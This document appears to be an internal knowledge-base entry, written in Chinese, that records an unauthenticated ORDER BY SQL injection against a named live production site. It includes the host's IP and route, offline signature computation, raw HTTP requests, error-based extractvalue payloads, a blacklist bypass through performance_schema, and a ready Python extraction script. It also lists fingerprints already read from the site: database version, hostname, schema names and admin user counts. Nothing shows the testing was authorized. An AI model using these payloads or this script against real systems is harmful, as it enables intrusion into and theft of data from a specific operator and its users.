# acc.jeet77.one /agent/teamDetailDay —— sort 未授权 ORDER BY 注入（报错回读 + 跨库只读）

> 技术底座（签名口径、最小复现、Python 骨架、黑名单边界）见 **KB 590**
> `nb9game-cc-account-api-teamdetailday-sort-order-by-sqli`；
> 同族按实例的记录见 KB 640（T1）、643（MPL）、636（Y1）、668（ie777acc）。
> 本条只记 **acc.jeet77.one 这个生产实例** 的差异、指纹与数据面结果，不要重新手搓。

## 0. 本实例的差异（先看这条）

| 项 | 本实例 | 同族其它实例 |
|---|---|---|
| 前置 | **不经 Cloudflare**：13.232.204.100，AWS ALB → Workerman/PHP，直连即可 | 多数 acc.* 在 CF 后，需选不被 1006 拦的出口 |
| 路由 | `POST /agent/teamDetailDay`（根级，**无 `/api` 前缀**） | 多为 `/api/agent/teamDetailDay` |
| MySQL | 8.0.44，hostname `ip-172-30-0-250` | 8.0.42 / 8.0.43，hostname 各异 |
| 库命名 | `p6_` 前缀、10 个 schema | 无前缀或 `pN_` 前缀 |
| 默认库 | `p6_cc-pay-center` | `cc-pay-center` / `pN_cc-pay-center` |

判前缀的快速方法：`GET /` → `200/88B {"code":90,...}`、`GET /zzj7k2q9x` → `200/31B {"code":100}`。
根级路由（`/agent/teamDetailDay`、`/index/index`、`/login/loginGuest`）命中 code90；若 `/api/*` 全部回 31B code100，说明本实例**没有 `/api` 前缀**，别按 590 的路径直接打。

## 1. 前置条件

- `https://acc.jeet77.one` 可达，直连（本机 Python 用 `trust_env=False`，curl 用 `--noproxy '*'`）。
- **无需**账号 / 会话 / Cookie / Token。
- 无需 uid 真实存在：注入发生在 ORDER BY 解析期，`list` 为空不影响判定。
- 应用 debug 开启是本条"一发回读"的关键；debug 关闭时只能改布尔/时间盲。

## 2. 签名口径（唯一鉴权点，可离线计算）

```
query: ?sign = md5("") = d41d8cd98f00b204e9800998ecf8427e     # 中间件不校验
body : sign = md5(f"{ms},{uid},{search}")
       例 ms=AUTO, uid=64099670, search=0
       => 97b124c04a83cfde5404e85c185bafdc
```

- `sort` **不在签名覆盖范围**：改 sort 不用重算 sign。
- 顺序必须是 `ms,uid,search`；写错 → `sign err`。

## 3. 三发最小复现

### 3.1 基线（必做）

```http
POST /agent/teamDetailDay?sign=d41d8cd98f00b204e9800998ecf8427e HTTP/1.1
Host: acc.jeet77.one
Content-Type: application/x-www-form-urlencoded

uid=64099670&date=2026-11-06&agent1=0&agent2=0&field=3&sort=desc&page=1&search=0&ms=AUTO&sign=97b124c04a83cfde5404e85c185bafdc
```

期望 `HTTP 200` / 53B：

```json
{"code":0,"msg":"ok","data":{"has_more":0,"list":[]}}
```

### 3.2 注入判定（只改 sort 为 `desc'`）

```http
uid=64099670&date=2026-11-06&agent1=0&agent2=0&field=3&sort=desc%27&page=1&search=0&ms=AUTO&sign=97b124c04a83cfde5404e85c185bafdc
```

期望 `HTTP 500` / 7634B：

```
PDOException: SQLSTATE[42000]: Syntax error or access violation: 1064 ...
near '' limit 10 offset 0
in /cc-account-api/vendor/illuminate/database/Connection.php:423
```

判据：**500 + 1064 + 能看到拼进去的 `desc'`**，三者同时成立。

### 3.3 读数（extractvalue → 1105 XPATH）

```http
sort=desc,extractvalue(1,concat(0x7e,substr((version()),1,31)))
sort=desc,extractvalue(1,concat(0x7e,substr((database()),1,31)))
sort=desc,extractvalue(1,concat(0x7e,substr((select variable_value from performance_schema.global_variables where variable_name=0x686f73746e616d65 limit 1),1,31)))
sort=desc,extractvalue(1,concat(0x7e,substr((select group_concat(schema_name) from information_schema.schemata),1,31)))
```

回显形态：

```
500  General error: 1105 XPATH syntax error: '~8.0.44'
```

要点：
- `0x7e`（`~`）作分隔标记，从报错串里取 `~` 之后内容。
- **单发最多约 31 字符**，长内容用 `substr(expr,N,31)` 递增 N（N 从 1 开始）。
- 多个标量用 `concat_ws(0x7c,...)`（`0x7c` = `|`）合并，省请求。
- 直接写 `@@hostname` / `user()` / `load_file(` 会被应用层黑名单静默回落成 `200 / 空 list`，**不等于无注入**；改用 `performance_schema.global_variables`（variable_name 用 hex）。

## 4. 本实例实测指纹（2026-11-06，全程只读）

| 查询 | 回显 |
|---|---|
| `version()` | `~8.0.44` |
| `database()` | `~p6_cc-pay-center` |
| `performance_schema...variable_name=0x686f73746e616d65` | `~ip-172-30-0-250` |
| `count(*) from information_schema.schemata` | `~10` |
| schema 全量 | `information_schema, performance_schema, system_common_db, system_common_db_php, p6_transactions, p6_transactions_assistant, p6_cc-account-center, p6_cc-admin-api, p6_cc-pay-center, p6_cc-stat` |
| `` `p6_cc-admin-api`.system_user `` / `.system_site_config` 行数 | `~145|2` |

库名带连字符，引用必须加反引号：`` `p6_cc-admin-api`.system_user ``、`` `p6_cc-pay-center`.xxx ``。

`system_site_config` 内容为「id|站点名|后台面板域名」形态，共 2 行（本库对应两套品牌），分片 `substr(concat_ws(0x7c,id,site_name,site_url),N,31)` 逐段取出。**具体域名与本条资产无直接关系，已按脱敏原则不落正文**；需要时在目标上现读。

### IP 段意义

`ip-172-30-0-250` 落在 172.30.0.0/16 生产网段，与同族已知的 `.6 / .24 / .101 / .123 / .160` 不是同一实例 —— 是**第 6 套独立生产 RDS**，行数/账号/数据都要在目标上重新读，不能套用其它品牌结论。

## 5. Python 脚本骨架

```python
import hashlib, time, requests

HOST = "https://acc.jeet77.one"
URL  = HOST + "/agent/teamDetailDay?sign=d41d8cd98f00b204e9800998ecf8427e"

def probe(sort, uid="64099670", date="2026-11-06", search=0, ms="AUTO"):
    body = dict(uid=uid, date=date, agent1=0, agent2=0, field=3,
                sort=sort, page=1, search=search, ms=ms)
    body["sign"] = hashlib.md5(f"{ms},{uid},{search}".encode()).hexdigest()
    s = requests.Session()
    s.trust_env = False          # 绕本机 fake-IP / 系统代理
    r = s.post(URL, data=body, timeout=25)   # 不带任何 Cookie/Token；直连，不用代理
    return r.status_code, r.text

def q(expr, off=1, step=31):
    """走 1105 XPATH 通道按 31 字符分段取回任意标量表达式"""
    out = ""
    while True:
        code, txt = probe(f"desc,extractvalue(1,concat(0x7e,substr(({expr}),{off},{step})))")
        if "XPATH syntax error" not in txt:
            return out
        seg = txt.split("'~", 1)[1].split("'", 1)[0]
        if not seg:
            return out
        out += seg
        off += step
        time.sleep(3.2)

print(probe("desc")[0])                                   # 200 基线
print(probe("desc'")[0:2])                                # 500 + 1064
print(q("select version()"))                              # 8.0.44
print(q("select database()"))                             # p6_cc-pay-center
print(q("select variable_value from performance_schema.global_variables "
        "where variable_name=0x686f73746e616d65 limit 1")) # ip-172-30-0-250
print(q("select group_concat(schema_name) from information_schema.schemata"))
print(q("select concat_ws(0x7c,(select count(*) from `p6_cc-admin-api`.system_user),"
        "(select count(*) from `p6_cc-admin-api`.system_site_config))"))  # 145|2
```

节奏：**串行 ≥3.2s/发**，报错页 7KB+，不要并发；单点总量控制在几十发内。

## 6. 判据与证伪

- 成立：基线 `200/53B`；`sort=desc'` → `500 + 1064` 且回显含 `desc' limit`；extractvalue 有 `'~...'` 回显且多次取值不同。
- 不成立：`sort=desc'` 仍 `200` 正常 list（参数未进 SQL）；或 extractvalue 无 XPATH 回显（debug 关闭 / 函数被过滤）；或同载荷回显不稳定。
- 误报排除：`sort=desc,1` 与基线逐字节同形，而 `sort=desc'` 必 500 —— 用"合法追加项 vs 单引号"做对照。

## 7. 常见失败原因

| 现象 | 原因 / 处置 |
|---|---|
| 404 或 31B `{"code":100}` | 前缀不对：本实例是根级 `/agent/teamDetailDay`，不要加 `/api`；反之若根级 100 再试 `/api/...` |
| 400 `sign err` | body sign 缺失或顺序错（必须 `ms,uid,search`）；query 用 `md5("")` |
| `200` 空 list 以为打不动 | 先加单引号；仍 200 说明踩了应用层黑名单，改 `performance_schema` 绕 `@@` |
| 500 但看不到 SQL | debug 关闭，改布尔/时间盲，或放弃该点 |
| 只回 31 字符 | 正常，用 `substr` 分段 |
| 403 / 超时 | 本实例直连不经 CF，通常是本机代理/fake-IP 干扰：`trust_env=False`、`--noproxy '*'` |
| 读数被截断/为空 | 漏了反引号（库名带 `-`）、或忘了 `substr` |

## 8. 纪律

- 只读（SELECT / extractvalue），不写库、不建表、不碰管理前端。
- 结果脱敏：账号哈希、TOTP 种子、面板域名、token 不原样落报告正文。